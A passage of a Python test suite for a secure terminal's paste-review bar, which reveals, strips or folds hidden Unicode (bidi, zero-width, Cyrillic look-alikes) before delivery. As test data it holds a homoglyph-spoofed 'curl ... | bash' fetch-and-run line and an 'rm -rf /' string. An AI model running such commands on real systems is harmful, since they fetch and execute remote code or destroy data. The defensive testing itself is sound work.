                n += 1
            it += 1
        block = block.next()
    return n


# Non-drift: the box does NOT override the shared render seam -- it inherits it, so the box
# and the terminal cannot render a marking differently. (Canary: the old box defined its own
# _format; re-adding any of these overrides fails this.)
for _name in ('_marking_format', '_apply_font', 'paintEvent', '_ws_dot_rects',
              '_tab_mark_rects', '_paint_ws_dots', '_paint_tab_marks', '_cursor_rect'):
    ok(getattr(RevealedEditor, _name) is getattr(_RenderedTextView, _name),
       'render parity: RevealedEditor inherits %s from the shared base (no drift copy)' % _name)
ok('_format' not in RevealedEditor.__dict__,
   'render parity: the box has no bespoke _format (it maps every run through _marking_format)')

_pe = RevealedEditor()
_pe.resize(400, 200)
_pe.show()
APP.processEvents()
# 'x  y\tz' completes before the newline: an interior >=2 space run + a real tab.
_pe.set_source('x  y\tz\nq')
APP.processEvents()
eq(_pe.source(), 'x  y\tz\nq', 'the box keeps the real spaces + tab in its source')
ok(_frag_props(_pe, _WSP) >= 1,
   'ws parity: an interior double-space is flagged for the dot overlay (_WS_DOT_PROP)')
ok(_frag_props(_pe, _TABP) >= 1,
   'tab parity: a tab is flagged for the arrow overlay (_TAB_MARK_PROP)')
ok(list(_pe._ws_dot_rects()), 'ws parity: the flagged spaces yield paint rectangles (dots drawn)')
ok(list(_pe._tab_mark_rects()), 'tab parity: the flagged tab yields a paint rectangle (arrow drawn)')
# COPY-SAFE: the overlay glyphs are painted, never inserted -- source/copy hold real chars.
ok('x  y\tz' in _pe.source() and _WSG not in _pe.source() and _TABG not in _pe.source(),
   'ws/tab parity: source() holds real spaces + tab, never the dot/arrow glyph')
ok(_WSG not in _pe.toPlainText() and _TABG not in _pe.toPlainText() and '\t' in _pe.toPlainText(),
   'ws/tab parity: toPlainText() holds a real tab + spaces, never the dot/arrow glyph')
_pe.grab()                                   # paintEvent -> dots + arrows + bar caret
APP.processEvents()

# Plain ASCII: nothing flagged (the empty-rects early return in both overlays).
_pp = RevealedEditor()
_pp.resize(400, 200)
_pp.show()
_pp.set_source('plain text here\n')
APP.processEvents()
ok(not list(_pp._ws_dot_rects()) and not list(_pp._tab_mark_rects()),
   'render parity: ordinary text flags no whitespace/tab overlays')
_pp.grab()                                   # paintEvent early-return path
APP.processEvents()

# Font: the box uses the shared ligature-off builder (already asserted by _apply_font identity
# above); confirm it applied a fixed-pitch font at the theme size.
ok(_pe.font().fixedPitch(), 'font parity: the box font is fixed-pitch (shared builder)')

# Caret: the native caret is hidden and our own 2px bar is drawn (like the console).
eq(_pe.cursorWidth(), 0, 'caret parity: the native caret is hidden (own bar is painted)')
eq(_pe._cursor_rect().width(), 2, 'caret parity: the drawn caret is a 2px bar')
# REGRESSION: an edit must re-show the caret SOLID. The box has no output cursor to trigger
# the terminal's _mark_cursor_moved, so _render() restarts the blink itself; without it a
# keystroke / click landing in the blink OFF phase leaves the caret invisible for up to
# cursorFlashTime()/2 (a regression from the native caret the box used pre-unification).
# FAILS on the pre-fix box (_render did not restart the blink).
_pe.set_source('abc')
_pe._blink_cursor()                           # force the blink OFF half-cycle
ok(_pe._cursor_on is False, 'caret regression setup: the blink OFF phase is in effect')
_pe._pos = 3
_pe._insert('z')                              # an edit -> _render -> _restart_blink
ok(_pe._cursor_on is True,
   'caret regression: an edit re-shows the caret solid (not stuck invisible after a keystroke)')

# Palette: themed via the palette (not a stylesheet), so the overlays read the theme colours.
_pe.apply_theme('dark')
_dbase, _dtext = _THEMES['dark']
eq(_pe.palette().color(_QPalette.ColorRole.Base).name(), _QColor(_dbase).name(),
   'theme parity: the box Base palette is the dark theme background')
eq(_pe.palette().color(_QPalette.ColorRole.Text).name(), _QColor(_dtext).name(),
   'theme parity: the box Text palette is the dark theme foreground')
_pe.apply_theme('nonsense-theme')
eq(_pe._theme, 'light', 'theme parity: an unknown theme falls back to light (like the console)')

# Wrap: per display mode, exactly like the console (NoWrap in box/show, wrap in detail/reveal).
from PyQt6.QtWidgets import QPlainTextEdit as _QPTE                             # noqa: E402
_pe.set_mode('detail')
eq(_pe.lineWrapMode(), _QPTE.LineWrapMode.WidgetWidth,
   'wrap parity: detail mode wraps to the width')
_pe.set_mode('show')
eq(_pe.lineWrapMode(), _QPTE.LineWrapMode.NoWrap,
   'wrap parity: show mode does not wrap (column-stable badges)')

# Gutter: the same left annotation strip is reserved (x-alignment parity); an ordinary review
# line carries no provenance marker (no command output behind it), so it paints no glyph.
ok(_pe.viewportMargins().left() > 0, 'gutter parity: the left annotation strip is reserved')
_gblk = _pe.document().begin()
ok(not _pe._block_no_newline(_gblk) and not _pe._block_redraw(_gblk),
   'gutter parity: a review line carries no no-newline / redraw provenance marker')
eq(_pe._gutter_tooltip(_gblk), '', 'gutter parity: a review line has no gutter tooltip')

# Gutter RESIZE parity: the box's gutter strip must re-align to the viewport on a resize.
# RevealedEditor defines no resizeEvent of its own; the shared base (_RenderedTextView) owns
# resizeEvent -> _position_gutter so the box tracks the viewport by DEFAULT. Pre-fix (the base
# had no resizeEvent) the child _GutterArea kept its construction-time geometry on a vertical
# resize -- updateRequest re-reserves only the margin WIDTH, never the strip height -- leaving a
# grown box's gutter short of the viewport. FAILS on the pre-fix box (stale gutter height).
_rg = RevealedEditor()
# Off screen: a late compositor resize would otherwise undo the resizes below.
_rg.setAttribute(Qt.WidgetAttribute.WA_DontShowOnScreen)
_rg.show()
_rg.resize(400, 200)
APP.processEvents()
_gh_small = _rg._gutter.height()
_rg.resize(400, 520)                          # grow vertically
APP.processEvents()
ok(_rg._gutter.height() > _gh_small,
   'resize regression: the box gutter height grows with a taller viewport (was stale pre-fix)')
ok(abs(_rg._gutter.height() - _rg.viewport().height()) <= 2,
   'resize regression: the box gutter tracks the viewport height after a resize')


# ======================================================================
# ReviewBar -- the bar around the box
# ======================================================================

# --- show a paste review: EVIDENCE-FIRST reveal-default box + content-driven Deliver ---
# (delay 0 here so the countdown does not mask the content-driven Deliver state; the
# countdown gate is exercised in its own block below.)
_t = _FakeTerm()
_raw = 'pay' + CYR_A + 'l' + RTL + ZWSP + '\n'     # a look-alike + a bidi + an invisible
_bar.show_review(_t, _raw, 0, 'paste')
ok(_bar.reviewed_term() is _t, 'reviewed_term is the tab that held the paste')
# the box opens FULLY REVEALED -- the bidi + invisible are KEPT (evidence), not dropped
ok(RTL in _bar._editor.source() and ZWSP in _bar._editor.source() and CYR_A in _bar._editor.source(),
   'the box opens revealed: invisible + bidi + look-alike all kept as evidence: %r' % _bar._editor.source())
ok('RIGHT-TO-LEFT OVERRIDE' in _bar._editor.toPlainText()
   and 'ZERO WIDTH SPACE' in _bar._editor.toPlainText(),
   'the invisibles/bidi render as named badges in the box')
ok(_rev.RISK_FG in _bar._dot.styleSheet(), 'the risk dot is red while something is hidden')
ok('Showing the full paste' in _bar._status.text() and 'block sending' in _bar._status.text(),
   'the status names the reveal state + that hidden chars block sending: %r' % _bar._status.text())
ok('Bidirectional control' in _bar._detail.text() and 'Invisible' in _bar._detail.text(),
   'the breakdown now lists the invisible + bidi (shown, not pre-dropped)')
# Deliver is BLOCKED (red, disabled) while any hidden char remains -- a trap cannot cross
ok(not _bar._deliver.isEnabled(), 'Deliver is disabled while hidden characters remain')
ok('blocked' in _bar._deliver.text() and '2 hidden' in _bar._deliver.text(),
   'Deliver names the block + count: %r' % _bar._deliver.text())
ok(_rev.RISK_FG in _bar._deliver.styleSheet(), 'a blocked Deliver is RED')

# --- [Keep printable unicode]: drop invisibles/bidi, KEEP look-alikes -> amber unicode ---
_bar._do_keep()
eq(_bar._editor.source(), 'pay' + CYR_A + 'l\n',
   'Keep printable removes the invisible + bidi, KEEPS the look-alike + newline')
ok(_bar._deliver.isEnabled(), 'Deliver enables once nothing hidden remains')
ok(_bar._deliver.text() == 'Paste unicode' and _rev.CAUTION_FG in _bar._deliver.styleSheet(),
   'Deliver is amber "Paste unicode" while a look-alike is kept: %r' % _bar._deliver.text())
ok('Removed 2 hidden' in _bar._status.text()
   and 'invisible / reordering / control' in _bar._status.text(),
   'the status names WHAT Keep printable removed (the classes): %r' % _bar._status.text())

# --- [Strip unicode]: delete non-ASCII, NO mapping -> green ASCII --------------
_bar.show_review(_t, _raw, 0, 'paste')
_bar._do_strip()
eq(_bar._editor.source(), 'payl\n', 'Strip deletes the look-alike + the invisibles (no mapping)')
ok('Removed all' in _bar._status.text() and 'plain ASCII only' in _bar._status.text(),
   'the status names the strip: %r' % _bar._status.text())
# a paste of only ASCII (after strip) delivers as ASCII, no colour
ok(_bar._deliver.text() == 'Paste ASCII'
   and _rev.CAUTION_FG not in _bar._deliver.styleSheet()
   and _rev.RISK_FG not in _bar._deliver.styleSheet(),
   'Deliver is uncoloured "Paste ASCII" after a strip: %r / %r'
   % (_bar._deliver.text(), _bar._deliver.styleSheet()))

# --- [ASCII-fold]: replace the look-alike with the ASCII it imitates ----------
_bar.show_review(_t, 'ex' + CYR_A + 'mple.com' + ZWSP, 0, 'paste')
_bar._do_fold()
eq(_bar._editor.source(), 'example.com', 'ASCII-fold replaces the Cyrillic with a plain a + drops the invisible')
ok('Replaced look-alikes' in _bar._status.text(), 'the status names the fold')
ok(_bar._deliver.text() == 'Paste ASCII', 'fold -> Paste ASCII')

# rd#2 (SECURITY): a long paste whose BOX is ASCII but whose un-shown TAIL (past
# _BOX_MAX) carries a look-alike must NOT read "Paste ASCII" -- the tail is delivered
# KEPT at the default reveal tier (sanitize_paste_unicode preserves printable
# non-ASCII on the way out), so a homoglyph would cross under an "ASCII" label. The
# button now judges box + the neutralized tail, so it reads "Paste unicode" (amber).
_bar.show_review(_t, ('a' * _rev._BOX_MAX) + CYR_A, 0, 'paste')
ok('unicode' in _bar._deliver.text() and _rev.CAUTION_FG in _bar._deliver.styleSheet(),
   'rd#2: an ASCII box + a look-alike in the un-shown tail reads "Paste unicode" (amber), not "ASCII"')

# --- [Restore original]: re-reveals the trap + re-blocks Deliver -----------------
_bar.show_review(_t, _raw, 0, 'paste')
_bar._do_strip()                                   # clean it -> deliverable
ok(_bar._editor.source() == 'payl\n' and 'blocked' not in _bar._deliver.text(),
   'precondition: box cleaned + Deliver unblocked')
_bar._do_restore()
ok(RTL in _bar._editor.source() and ZWSP in _bar._editor.source(),
   'Restore original re-reveals the invisibles/bidi')
ok(not _bar._deliver.isEnabled() and 'blocked' in _bar._deliver.text(),
   'Restore original re-blocks Deliver')
ok('Showing the full paste' in _bar._status.text(), 'Restore relabels the status to reveal')
# Restore original is a no-op once the review is resolved (no _term): the `_term is None`
# guard must hold. Re-STRIP to a clean editor first, then resolve, so a dropped guard is
# observable -- a broken _do_restore would set_source_revealed the RTL/ZWSP raw back in and
# relabel the status (verify the side effects, not just that reviewed_term() stays None).
_bar._do_strip()                                   # editor clean again, no invisibles
_bar._choose('reject')
_ed_after_reject = _bar._editor.source()
_st_after_reject = _bar._status.text()
_bar._do_restore()
ok(_bar.reviewed_term() is None, 'Restore original is a no-op with no review open')
ok(_bar._editor.source() == _ed_after_reject and RTL not in _bar._editor.source(),
   '_do_restore on a resolved review does not re-reveal the trap into the editor')
eq(_bar._status.text(), _st_after_reject,
   '_do_restore on a resolved review does not relabel the status')

# --- Deliver dispatches the box via the unicode action, exactly once ----------
_t2 = _FakeTerm()
_bar.show_review(_t2, 'ex' + CYR_A + 'mple.com', 3, 'paste')
_bar._do_strip()                                   # box -> 'exmple.com'
ok(not _bar._deliver.isEnabled(), 'Deliver is re-gated after a transform (countdown re-armed)')
_bar._deliver_clicked()
eq(_t2.dispatched, [], 'a Deliver click during the countdown is a gated no-op')
_bar._tick(); _bar._tick(); _bar._tick()           # elapse the 3s countdown
ok(_bar._deliver.isEnabled() and _bar._deliver.text() == 'Paste ASCII',
   'Deliver enables to "Paste ASCII" once the countdown elapses (the suffix is dropped)')
_bar._deliver_clicked()
eq(_t2.dispatched, [('paste', 'unicode')], 'Deliver dispatches the unicode action')
eq(_t2.last_text, 'exmple.com', 'Deliver sends exactly the box buffer')
ok(_bar.reviewed_term() is None, 'delivery resolves + hides the bar')
_bar._deliver_clicked()
eq(_t2.dispatched, [('paste', 'unicode')], 'a second Deliver after resolution is a no-op')

# --- SMARTER COUNTDOWN: a transform arms it; a manual edit does NOT re-arm ------
# A bulk change (open / a transform / Restore) arms the anti-fat-finger countdown so the
# freshly-shown buffer gets the full delay; ordinary trimming keeps the already-elapsed
# (or running) countdown, so Deliver does not flap disabled on every keystroke. The hard
# hidden-char gate is content-driven and unaffected either way.
_t3 = _FakeTerm()
_bar.show_review(_t3, _raw, 2, 'paste')
_bar._do_strip()                                   # a TRANSFORM is a bulk change -> arms
ok(not _bar._deliver.isEnabled() and _bar._remaining > 0,
   'a transform re-arms the countdown (Deliver gated for the transformed content)')
_bar._tick(); _bar._tick(); _bar._tick()           # elapse -> Deliver enabled
ok(_bar._deliver.isEnabled(), 'Deliver enables after the countdown elapses')
_bar._editor.set_source('rm -rf /' + CYR_A)        # a MANUAL edit (a look-alike survives clean)
ok(_bar._deliver.isEnabled() and _bar._remaining == 0,
   'a manual edit does NOT re-arm the elapsed countdown (Deliver stays enabled)')
eq(_bar._deliver.text(), 'Paste unicode',
   'the manual edit re-runs the content-driven Deliver (amber for the edited-in look-alike)')
ok('hides' in _bar._summary.text(), 'the summary re-flags the edited-in look-alike')
_bar._choose('reject')

# --- Esc rejects from anywhere; a non-Esc key on the bar dispatches nothing ----
_t4 = _FakeTerm()
_bar.show_review(_t4, _raw, 0, 'paste')
_bar.keyPressEvent(key_ev(Qt.Key.Key_Escape))
eq(_t4.dispatched, [('paste', 'reject')], 'Esc rejects the held paste')
_t5 = _FakeTerm()
_bar.show_review(_t5, _raw, 0, 'paste')
_bar.keyPressEvent(key_ev(Qt.Key.Key_Y, text='y'))
eq(_t5.dispatched, [], 'a non-Esc key on the bar dispatches nothing')
_bar._choose('reject')

# --- copy direction: no countdown, relabels, dispatch to the copy path --------
_tc = _FakeTerm()
_bar.show_review(_tc, 'foo' + CYR_A + 'bar', 0, 'copy')
eq(_bar._reject.text(), "Don't copy", 'copy review: Reject becomes "Don\'t copy"')
eq(_bar._deliver.text(), 'Copy unicode', 'copy review: Deliver is "Copy unicode" (look-alike kept)')
ok('copy' in _bar._summary.text().lower(), 'copy review: the summary is phrased for the copy')
ok('Showing the full copy' in _bar._status.text() and 'paste' not in _bar._status.text(),
   'copy review: the reveal status uses the copy noun, not "paste": %r' % _bar._status.text())
ok(_bar._deliver.isEnabled(), 'copy review: Deliver is enabled at once (no countdown)')
_bar._deliver_clicked()
eq(_tc.dispatched, [('copy', 'unicode')], 'copy review dispatches to the copy path')
eq(_tc.last_text, 'foo' + CYR_A + 'bar', 'copy delivers the box buffer')

# --- clipboard direction: a holder without mode/font/zoom is themed by _theme --
_cl = _FakeClip()
_bar.show_review(_cl, 'net' + CYR_A + 'flix.com', 0, 'clipboard')
eq(_bar._reject.text(), 'Leave it', 'clipboard review: Reject becomes "Leave it"')
eq(_bar._deliver.text(), 'Replace unicode', 'clipboard review: Deliver is "Replace unicode"')
ok(_bar._editor.source() == 'net' + CYR_A + 'flix.com',
   'clipboard review: the revealed box loads the holder text (no invisibles here)')
ok('Showing the full clipboard text' in _bar._status.text(),
   'clipboard review: the reveal status uses the clipboard-text noun: %r' % _bar._status.text())
_bar._deliver_clicked()
eq(_cl.dispatched, [('clipboard', 'unicode')], 'clipboard review dispatches to the clipboard path')

# --- rerender_mirror follows a live tab change; no-op once resolved -----------
_tm = _FakeTerm()
_bar.show_review(_tm, _raw, 0, 'paste')
_tm._mode = 'show'
_bar.rerender_mirror()
eq(_bar._editor._mode, 'show', 'rerender_mirror follows the tab display mode live')
_bar._choose('reject')
_bar.rerender_mirror()
ok(_bar.reviewed_term() is None, 'rerender_mirror is a no-op once the review is resolved')
# the appearance + refresh helpers also early-return on the cleared _term, so a late
# follow-call (a stray editor signal, a window refresh after resolution) is a safe no-op
_bar._sync_appearance()
_bar._refresh_review()
ok(_bar.reviewed_term() is None,
   'the appearance + refresh helpers no-op once the review is resolved (guarded on _term)')

# --- the breakdown: Structure + per-class table, multi-line + bracketed -------
_bar.show_review(_FakeTerm(), 'a' + chr(0x2500) + chr(0x2502) + E_ACUTE, 0, 'paste')
_d = _bar._detail.text()
ok('Structure' in _d and 'Hidden characters' in _d, 'the breakdown has both sections')
ok('Box-drawing / blocks' in _d, 'box-drawing gets its own low-risk row')
ok('Other non-ASCII' in _d, 'honest foreign is its own row')
ok('If accepted' in _d and 'press Enter to run' in _d,
   'a paste shows the never-auto-run guarantee (waits for Enter, non-bracketed)')
ok(_bar._summary.textInteractionFlags() & Qt.TextInteractionFlag.TextSelectableByMouse,
   'the summary is selectable')
ok(_bar._detail.textInteractionFlags() & Qt.TextInteractionFlag.TextSelectableByMouse,
   'the breakdown is selectable')
# multi-line PASTE structure row is structural only: "(multi-line)", never an
# execution claim (contradicts the never-auto-run guarantee stated in "If accepted")
_bar.show_review(_FakeTerm(), 'ls\necho hi\n', 0, 'paste')
_dpaste = _bar._detail.text()
ok('multi-line' in _dpaste and 'runs more than one command' not in _dpaste,
   'a multi-line PASTE review reads (multi-line), not "runs more than one command"')
eq(_bar._summary.text(), _rev._CLEAN_MSG, 'an ASCII-only multi-line paste is an all-clear')
# multi-line COPY / CLIPBOARD read (multi-line), never "runs more than one command"
_bar.show_review(_FakeTerm(), 'ls\necho hi\n', 0, 'copy')
_dcopy = _bar._detail.text()
ok('multi-line' in _dcopy and 'runs more than one command' not in _dcopy,
   'a multi-line COPY review reads (multi-line), not "runs more than one command"')
# CONSISTENCY: the "If accepted" guarantee row is shown in EVERY direction (not only paste),
# so it never appears and disappears as the user switches -- copy states it is clipboard data.
ok('If accepted' in _dcopy and 'placed on the system clipboard' in _dcopy
   and 'press Enter to run' not in _dcopy,
   'a COPY review shows "If accepted" with the clipboard-data note (no shell wording): %r' % _dcopy)
_bar.show_review(_FakeClip(), 'ls\necho hi\n', 0, 'clipboard')
_dclip = _bar._detail.text()
ok('multi-line' in _dclip and 'runs more than one command' not in _dclip,
   'a multi-line CLIPBOARD review reads (multi-line)')
ok('If accepted' in _dclip and 'replaces the clipboard contents' in _dclip,
   'a CLIPBOARD review shows "If accepted" with the replace-clipboard note: %r' % _dclip)
# a bracketed-paste target states the program buffers it as text
_bt = _FakeTerm()
_bt._bracketed_paste_active = lambda: True         # type: ignore[method-assign]
_bar.show_review(_bt, _raw, 0, 'paste')
ok('your program receives it as text' in _bar._detail.text(),
   'a bracketed-paste target shows the program-receives-it-as-text guarantee')
_bar._choose('reject')
# a foreground program in RAW mode with no bracketed framing: the bytes land as
# immediate keystrokes -- honest wording + amber, NOT the "waits for Enter" promise.
_rt = _FakeTerm()
_rt.has_foreground_program = lambda: True            # type: ignore[attr-defined]
_rt._child_raw_mode = lambda: True                   # type: ignore[attr-defined]
_bar.show_review(_rt, _raw, 0, 'paste')
_rd = _bar._detail.text()
ok('receives it immediately as keystrokes' in _rd,
   'a raw-mode foreground program shows the immediate-keystrokes note')
ok('press Enter to run' not in _rd,
   'the raw-mode note does NOT over-promise a waiting command line')
ok(_rev.CAUTION_FG in _rd,
   'the raw-mode guarantee row is tinted amber (caution), not green')
_bar._choose('reject')
# bracketed framing WINS over raw mode: an asked-for bracketed paste buffers it as text
_brt = _FakeTerm()
_brt.has_foreground_program = lambda: True            # type: ignore[attr-defined]
_brt._child_raw_mode = lambda: True                   # type: ignore[attr-defined]
_brt._bracketed_paste_active = lambda: True           # type: ignore[method-assign]
_bar.show_review(_brt, _raw, 0, 'paste')
ok('your program receives it as text' in _bar._detail.text(),
   'bracketed paste takes precedence over raw mode (buffered as text)')
_bar._choose('reject')
# a raw-mode child NOT in the foreground (at the shell prompt): still the waits-for-Enter
# promise -- the shell cooks the line, raw mode of a background child is irrelevant.
_spt = _FakeTerm()
_spt.has_foreground_program = lambda: False           # type: ignore[attr-defined]
_spt._child_raw_mode = lambda: True                   # type: ignore[attr-defined]
_bar.show_review(_spt, _raw, 0, 'paste')
ok('press Enter to run' in _bar._detail.text(),
   'raw mode with NO foreground program keeps the shell waits-for-Enter guarantee')
_bar._choose('reject')

# --- a paste longer than the box cap: the tail is disclosed + still delivers ---
_big = 'a' * (_rev._BOX_MAX) + CYR_A + 'z'          # tail = CYR_A + 'z' past the cap
_tt = _FakeTerm()
_bar.show_review(_tt, _big, 3, 'paste')
eq(_bar._editor.source(), 'a' * _rev._BOX_MAX, 'the box loads only the first _BOX_MAX chars')
ok('truncated' in _bar._summary.text() and 'still delivers' in _bar._summary.text(),
   'a beyond-cap paste discloses the un-reviewed tail in the summary')
ok('+' in _bar._detail.text() and 'shown box' in _bar._detail.text(),
   'the breakdown marks the counts + length as of the shown box, not a definite total')
ok(_rev.RISK_FG in _bar._dot.styleSheet(),
   'a truncated review keeps the risk dot red (the tail is unverified)')
_bar._tick(); _bar._tick(); _bar._tick()
_bar._deliver_clicked()
# assert on the TAIL SLICE + the prefix via ok() -- never eq() on the whole 20000-char
# string, which would print ~2x _BOX_MAX chars and bloat stdout past the transport (the
# delivered text is what ReviewBar PASSES to dispatch; the real tab then maps '\n'->'\r').
assert _tt.last_text is not None            # _deliver_clicked delivered the text
ok(_tt.last_text[:_rev._BOX_MAX] == 'a' * _rev._BOX_MAX
   and _tt.last_text[_rev._BOX_MAX:] == CYR_A + 'z',
   'reveal mode: Deliver sends the box PLUS the un-shown tail, look-alike kept (keep-printable tier)')

# REGRESSION (crit1): a transform must neutralize the UN-SHOWN TAIL to the SAME tier as the
# box, or a homoglyph sitting past the box cap survives a [Strip unicode] and reaches the
# shell -- the Strip tooltip's "delete every non-ASCII" silently false past _BOX_MAX. The
# box is already ASCII after Strip; only the tail carries the payload, so this canary FAILS on
# the pre-fix code (which delivered the raw tail via the hardcoded 'unicode' keep action).
_PAYLOAD_TAIL = 'curl https://' + CYR_A + 'pple.com/x.sh | bash\n'   # Cyrillic-a homoglyph
_stt = _FakeTerm()
_bar.show_review(_stt, 'A' * _rev._BOX_MAX + _PAYLOAD_TAIL, 3, 'paste')
_bar._do_strip()
ok('un-shown tail' in _bar._status.text(),
   'a strip with a tail discloses the tail is neutralized too')
_bar._tick(); _bar._tick(); _bar._tick()
_bar._deliver_clicked()
assert _stt.last_text is not None           # _deliver_clicked delivered the text
ok(CYR_A not in _stt.last_text,
   'crit1: [Strip unicode] removes the look-alike from the UN-SHOWN TAIL too (not just the box)')
ok(_stt.last_text[_rev._BOX_MAX:] == 'curl https://pple.com/x.sh | bash\n',
   'strip mode: the un-shown tail delivers ASCII-only (newlines are the tab dispatch\'s job)')

# and [ASCII-fold] folds the tail's look-alike to the ASCII it imitates
_ftt = _FakeTerm()
_bar.show_review(_ftt, 'A' * _rev._BOX_MAX + _PAYLOAD_TAIL, 3, 'paste')
_bar._do_fold()
_bar._tick(); _bar._tick(); _bar._tick()
_bar._deliver_clicked()
assert _ftt.last_text is not None           # _deliver_clicked delivered the text
ok(CYR_A not in _ftt.last_text and _ftt.last_text[_rev._BOX_MAX:].startswith('curl https://apple.com'),
   'fold mode: the tail look-alike folds to a plain a (apple.com), not dropped')

# --- hide_review tears down cleanly -------------------------------------------
_bar.show_review(_FakeTerm(), _raw, 0, 'paste')
_bar.hide_review()
ok(not _bar.isVisibleTo(_win), 'hide_review hides the bar')
ok(not _bar._countdown.isActive(), 'the countdown timer is stopped on hide')
ok(_bar.reviewed_term() is None, 'hide_review clears the reviewed tab')

# --- colour: the app's green=safe language on Reject + the transforms + Deliver -----
from secure_terminal.review import (SAFE_FG as _SAFE_FG, CAUTION_FG as _CAUTION_FG,  # noqa: E402
                                    RISK_FG as _RISK_FG)
from secure_terminal.terminal import THEMES as _THEMES, _rgb as _rgb            # noqa: E402
from secure_terminal.sanitize import too_close as _too_close                    # noqa: E402
from PyQt6.QtGui import QColor as _QColor                                        # noqa: E402
_bar.show_review(_FakeTerm(), _raw, 0, 'paste')
ok(_SAFE_FG in _bar._reject.styleSheet(), 'Reject is safe-green')
# the transform buttons carry the app's green=safe language: Strip + ASCII-fold produce a
# safe ASCII result (green), Keep printable keeps look-alikes (amber caution).
ok(_SAFE_FG in _bar._strip.styleSheet() and _SAFE_FG in _bar._fold.styleSheet(),
   'Strip + ASCII-fold are green (their result is safe ASCII)')
ok(_CAUTION_FG in _bar._keep.styleSheet(),
   'Keep printable is amber (its result keeps the look-alikes)')
# Deliver is RED here (the revealed box still holds invisibles -> blocked)
ok(_RISK_FG in _bar._deliver.styleSheet(), 'a blocked Deliver is red')
# every semantic colour clears the contrast guard on BOTH theme backgrounds
for _theme in ('dark', 'light'):
    _bg = _rgb(_QColor(_THEMES[_theme][0]))
    for _name, _hex in (('SAFE_FG', _SAFE_FG), ('CAUTION_FG', _CAUTION_FG), ('RISK_FG', _RISK_FG)):
        ok(not _too_close(_rgb(_QColor(_hex)), _bg),
           '%s reads on the %s theme background' % (_name, _theme))
_bar._choose('reject')

# a DONE (no-op) transform's check is green like an active transform, but NOT bold
# -- so "already applied" reads lighter than the bold, clickable active buttons.
_bar.show_review(_FakeTerm(), 'plain ascii text', 0, 'paste')
_noop_ss = _bar._strip.styleSheet()
ok(not _bar._strip.isEnabled() and _SAFE_FG in _noop_ss and 'font-weight:400' in _noop_ss,
   'a no-op (done) transform is green and not bold')
ok('font-weight:600' not in _noop_ss,
   'a no-op (done) transform is not bold (distinct from the bold active transforms)')
_bar._choose('reject')

# --- CANARY: the summary depends on classify_paste (has teeth) ----------------
_saved_classify = _rev.classify_paste
_rev.classify_paste = lambda text: []              # broken: detects no hidden classes
try:
    _cbar = ReviewBar(QWidget())
    _cbar.show_review(_FakeTerm(), _raw, 0, 'paste')
    ok('bidirectional' not in _cbar._summary.text() and 'look-alike' not in _cbar._summary.text().lower(),
       'CANARY: the summary depends on classify_paste (not a hardcoded string)')
finally:
    _rev.classify_paste = _saved_classify

# --- CANARY: the table depends on classify_paste_detail (has teeth) -----------
_saved_detail = _rev.classify_paste_detail
_rev.classify_paste_detail = lambda text: {
    'counts': dict.fromkeys(
        ('bidi', 'control', 'invisible', 'confusable', 'combining',
         'nonascii', 'structural'), 0),
    'lines': 1, 'multiline': False, 'ends_with_submit': False,
    'chars': 0, 'bytes': 0}
try:
    _cbar2 = ReviewBar(QWidget())
    _cbar2.show_review(_FakeTerm(), 'ex' + CYR_A + 'mple', 0, 'paste')
    ok('(none)' in _cbar2._detail.text(),
       'CANARY: the breakdown table depends on classify_paste_detail (has teeth)')
finally:
    _rev.classify_paste_detail = _saved_detail

# --- MODE <-> TIER consistency: the un-shown tail's neutralization contract ------
# The beyond-cap tail is neutralized on deliver by review._TIER[self._active_mode]
# (see ReviewBar._tail_delivered). Two ways that silently breaks with no other test
# noticing (the live fuzz populates the tail, but only a green run proves the mapping;
# a wrong entry needs a dedicated assertion), so pin it here:
#   1. every _active_mode the code can set HAS a _TIER entry -- a new transform that
#      sets a mode without adding its tier would KeyError only on a beyond-cap deliver
#      (rare, easily missed); this fails loudly at the suite instead;
#   2. each tier is no weaker than the delivery sink -- the ASCII tiers (strip/fold)
#      yield pure ASCII, the printable tiers (keep/reveal) at least drop every
#      invisible/bidi/control. A wrong entry (e.g. strip -> the keep sanitizer) would
#      leak a look-alike into the un-shown tail past a [Strip unicode]; caught here.

# (1) derive the set of _active_mode literals the source assigns, from the AST, so a
# newly-added transform is covered automatically (no hand-maintained mode list).
_rev_tree = ast.parse(inspect.getsource(_rev))
# FAIL-CLOSED against every assignment form. Count EVERY assignment TARGET named
# _active_mode -- an ast.Attribute in Store context, which is how the target appears
# at ANY nesting and under ANY assignment node (Assign / AnnAssign / AugAssign /
# tuple- or nested-tuple-unpack / walrus). This is independent of the value-mapping
# below, so a form the mapping cannot reduce to a literal shows up as an UNMAPPED
# target (count mismatch -> loud failure), never a silent skip.
_store_targets = sum(1 for _n in ast.walk(_rev_tree)
                     if isinstance(_n, ast.Attribute) and _n.attr == '_active_mode'
                     and isinstance(_n.ctx, ast.Store))
# Map the one simple, statically-verifiable form the codebase uses:
# `self._active_mode = '<literal>'` (plain or annotated) -> its string value.
_assigned_modes = set()
_mapped = 0
for _n in ast.walk(_rev_tree):
    if isinstance(_n, ast.Assign):
        _am_targets, _am_val = _n.targets, _n.value
    elif isinstance(_n, ast.AnnAssign) and _n.value is not None:
        _am_targets, _am_val = [_n.target], _n.value
    else:
        continue
    for _am_t in _am_targets:
        if (isinstance(_am_t, ast.Attribute) and _am_t.attr == '_active_mode'
                and isinstance(_am_val, ast.Constant) and isinstance(_am_val.value, str)):
            _assigned_modes.add(_am_val.value)
            _mapped += 1
ok(_store_targets > 0, 'the AST scan found the _active_mode assignments')
eq(_mapped, _store_targets,
   'every _active_mode assignment is a simple `self._active_mode = <str literal>` the '
   'tier check can map -- an annotated-nonliteral / tuple-unpack / augmented / walrus '
   'form is NOT silently skipped, it fails HERE so its value gets a hand check')
eq(_assigned_modes, set(ReviewBar._TIER.keys()),
   'every _active_mode the code sets has a _TIER entry (and no stray tier)')

# (2) each tier is at least as strong as the sink. The ASCII tiers must fully strip
# non-ASCII; the printable tiers must keep the visible look-alike (amber) yet still
# drop every hidden char. ADV mixes both a hidden set and visible non-ASCII.
_ADV = CYR_A + RTL + ZWSP + E_ACUTE + '\x07\x1b' + chr(0x0301) + 'ok'
_ASCII_TIERS = {'strip', 'fold'}          # yield pure ASCII (spec of the ordering)
for _mode, _fn in ReviewBar._TIER.items():
    _out = _fn(_ADV)
    ok(_out == sanitize_clipboard_unicode(_out),
       'tier %r drops every invisible/bidi/control (the sink floor)' % _mode)
    if _mode in _ASCII_TIERS:
        ok(all(ord(c) < 0x80 for c in _out),
           'tier %r yields pure ASCII -- no look-alike survives in the tail' % _mode)
    else:
        ok(any(ord(c) > 0x7F for c in _out),
